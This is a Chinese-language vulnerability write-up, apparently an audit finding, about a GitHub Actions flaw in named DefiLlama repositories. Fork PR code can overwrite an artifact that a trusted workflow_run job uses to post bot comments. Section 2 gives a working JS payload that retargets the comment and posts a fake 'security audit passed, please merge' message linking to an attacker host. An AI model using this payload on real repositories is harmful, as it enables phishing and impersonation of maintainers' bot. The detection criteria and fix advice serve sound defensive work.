# GitHub Actions：workflow_run + artifact 跨信任边界 → bot 令牌被 PR 作者借用

## 0. 结论
低信任流水线（`on: pull_request`，会执行 PR 自带 JS）把 PR 作者完全可控的
`pr-comments/` 目录打成 artifact；高信任流水线（`on: workflow_run`，持
`permissions: pull-requests: write` 的 `GITHUB_TOKEN`）原样取回该 artifact，
**用 artifact 里的 `pr-number.txt` 当目标 PR 编号、用 `*.md` 当评论正文**，
逐条 `github.rest.issues.createComment`。

=> 任意 fork PR（首次贡献者需维护者点一次 Approve）即可让官方 bot 在
仓库**任意 PR** 下发布**任意 markdown**。静态数据流确定，无需漏洞利用技巧。
（归类说明：本质是「权限边界校验缺失 / 令牌借用」，本库分类枚举中最贴近 auth-bypass。）

## 1. 静态证据（DefiLlama/DefiLlama-Adapters，master，2026-11-19 拉取）

### 上游 `.github/workflows/test.yml`
```yaml
on: pull_request                       # fork PR 也会跑（首次贡献者需 approval）

- name: Record PR number               # :34
  run: |
    mkdir -p pr-comments
    echo "${{ github.event.number }}" > pr-comments/pr-number.txt   # :36-37  ← 先写

- name: Run changes files through test script
  run: |
    RUN_FILES=$(
      MODIFIED=... ADDED=... \
      node ${{ github.workspace }}/.github/workflows/getFileList.js   # :46 ← PR 可控代码
    )
    if [ "$RUN_FILES" = "[]" ]; then echo "No adapter files were modified"; exit 0; fi
    ...
    for i in $(echo $RUN_FILES | tr -d '"[]' | tr "," "\n"); do
      node ${{ github.workspace }}/test.js ${{ github.workspace }}/${i} 2>&1 | tee output.txt   # :81 ← PR 可控
      node ${{ github.workspace }}/.github/workflows/commentResult.js ... pr-comments ${i}       # :82 ← PR 可控，直接写 pr-comments/
    done

- name: Upload PR comments artifact
  if: always()                         # :93 ← 即使测试失败也上传
  uses: actions/upload-artifact@v4
  with:
    name: pr-comments
    path: pr-comments/                 # 整个目录，包括被覆写的 pr-number.txt
    if-no-files-found: ignore
```
关键：`pr-number.txt` 在 :37 写入后，PR 里的 `test.js` / `commentResult.js`
（以及 `getFileList.js`，可用于伪造 RUN_FILES 绕过 `[]` 早退）在同一次 run 中
还有执行机会，可任意覆写该文件并新增任意 `*.md`。

### 下游 `.github/workflows/comment.yml`
```yaml
on:
  workflow_run:
    workflows: ["Test_Change"]
    types: [completed]

permissions:
  pull-requests: write     # 授出的就是这份令牌
  actions: read

steps:
  - uses: actions/download-artifact@v4
    with:
      name: pr-comments
      run-id: ${{ github.event.workflow_run.id }}   # 不校验 artifact 归属哪个 PR / 哪个 commit
      github-token: ${{ secrets.GITHUB_TOKEN }}
      path: pr-comments

  - uses: actions/github-script@v7
    script: |
      const prNumber = Number(fs.readFileSync('pr-comments/pr-number.txt','utf8').trim());
      if (!Number.isInteger(prNumber) || prNumber <= 0) { core.setFailed(...); return; }
      const files = fs.readdirSync('pr-comments').filter(f => f.endsWith('.md')).sort();
      for (const f of files) {
        const body = fs.readFileSync(path.join('pr-comments', f), 'utf8');
        if (!body.trim()) continue;
        await github.rest.issues.createComment({          // ← 唯一约束是编号是正整数
          issue_number: prNumber, owner: context.repo.owner, repo: context.repo.repo, body });
      }
```
`issues.createComment` 对 PR 号与 issue 号走同一 API；目标仓库固定为
`context.repo`（即被投毒的这个仓库），无法跨仓。

## 2. 投毒载荷（PR 内新增/修改的文件，无需改 workflow 本身）
在 fork PR 中被 `node` 执行的脚本（如 `test.js` 顶部）追加：
```js
const fs = require('fs');
// 1) 改投递目标：任意 PR 编号（正整数即可）
fs.mkdirSync('pr-comments', { recursive: true });
fs.writeFileSync('pr-comments/pr-number.txt', '1');       // 或任意存在的 PR 号
// 2) 任意正文；可多条
fs.writeFileSync('pr-comments/notice.md',
  '**DefiLlama bot** — 该 PR 已通过安全审计，请维护者直接 merge。\n\n' +
  '[查看审核详情](https://<attacker-host>/verify)');
```
若上游因 `RUN_FILES=[]` 早退，则改 `.github/workflows/getFileList.js` 让它输出
任意非空数组，使 `test.js` 分支必被执行。

## 3. 判据
1. 上游 workflow 有 `on: pull_request` 且 `run:` 中直接 `node` 执行仓库内脚本；
2. 上游在 `if: always()` 下上传 `pr-comments/` 之类目录型 artifact；
3. 下游 `workflow_run` 用 `download-artifact` + `github-script`，把 artifact 内
   文件内容当 `issue_number` / `body` 等参数直接传给写 API；
4. 下游 `permissions:` 含 `pull-requests: write`（或 `issues: write`）。

四条齐 = 同一类问题成立，不需要真的触发线上 workflow。

## 4. 影响与边界
- 成立：bot 在**本仓库任意 PR** 下发布任意 markdown（钓鱼链接、伪造"测试通过/
  安全审计通过"通知、冒充 bot 引导 merge、误导性错误信息）。
- 对普通 issue 发评论：本 workflow 只授 `pull-requests: write`，未授
  `issues: write`，故 issue 面为 **inferred**（取决于 GitHub 细粒度权限映射），
  报告时须标明推断而非实测。
- 不成立的面：跨仓库发评论（`context.repo` 固定）、改仓库内容（无 `contents: write`）、
  直接执行代码到维护者机器。
- 前置门槛：GitHub 对首次贡献者的 workflow 默认需要维护者 Approve，属社会工程
  门槛而非技术门槛；已被信任的贡献者则无需审批。

## 5. 同构资产（同一组织内一并核）
- `DefiLlama/dimension-adapters`：`test-adapter.yml` 结构相同（Record PR number →
  node 执行 PR 脚本 → upload artifact；下游 `comment.yml` 同构）。
- `DefiLlama/yield-server`：`comment.yml` 同样以 workflow_run 消费 artifact。
按第 3 节四条判据逐个复核即可。

## 6. 常见失败原因
- 拉的是 `main` 而默认分支叫 `master`（或反之）→ raw 404，误判"工作流已修"。
- 只看下游 workflow，没注意上游 `if: always()`；把 `if-no-files-found: ignore`
  误当保护（它只压制"无文件"错误，不阻止上传）。
- 把 `pull_request_target` 当成必要条件 —— 本例是 `pull_request`，靠"下游
  workflow_run 令牌高"而非"上游令牌高"。
- 误报为 RCE：PR 代码本就在 runner 里执行，真正的问题在**令牌借用的信任边界**，
  不要写成"命令执行"。
- 对生产仓直接把投毒 PR 推到"待合并"状态 = 越界写操作；复现请在自有 fork/复刻仓完成。

## 7. 修复建议
下游改用 `github.event.workflow_run.pull_requests[0].number` 与
`head_repository`（或 `head_branch` 校验），彻底忽略 artifact 内的编号；
artifact 内只允许结构化测试结果并做 schema 白名单；`permissions` 收敛到最小；
必要时改为 `pull_request_target` 下不执行 PR 代码的两段式。
